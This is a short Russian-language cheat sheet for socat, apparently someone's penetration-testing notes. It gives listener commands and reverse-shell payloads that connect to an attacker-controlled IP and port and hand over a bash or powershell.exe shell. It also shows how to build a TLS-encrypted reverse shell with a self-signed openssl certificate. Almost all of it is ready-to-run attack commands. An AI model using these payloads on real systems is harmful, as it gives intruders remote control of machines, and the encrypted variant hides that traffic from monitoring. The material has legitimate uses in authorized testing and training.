# socat

*****


### Listeners для различных видов shell:
Базовый listener (не стабильный): **``socat TCP-L:<port> -``**
Полноценный listener: **``socat TCP-L:<port> FILE:`tty`,raw,echo=0``** (only Linux)

### Socat Payloads

1. Для базового listener:

**``socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:powershell.exe,pipes``** (only Windows)
**``socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:"bash -li"``** (for Linux)

2. Для продвинутого listener:

**``socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane``**

### Socat encrypted Shell
В socat есть возможность создания шифрованного канала:

1. Генерируются ключ (shell.key), самоподписанный сертификат (shell.crt) и сертификат на ключ (cert.pem) 

**``openssl req --newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt``**
**``cat shell.key shell.crt > shell.pem``**

2. Далее как полноценном listener:

**``socat OPENSSL-LISTEN:<port>,cert=shell.pem,verify=0 FILE:`tty`,raw,echo=0``**

3. Для обратного соединения:

**``socat OPENSSL:<LOCAL-IP>:<LOCAL-PORT>,verify=0 EXEC:/bin/bash``**
	
	
	

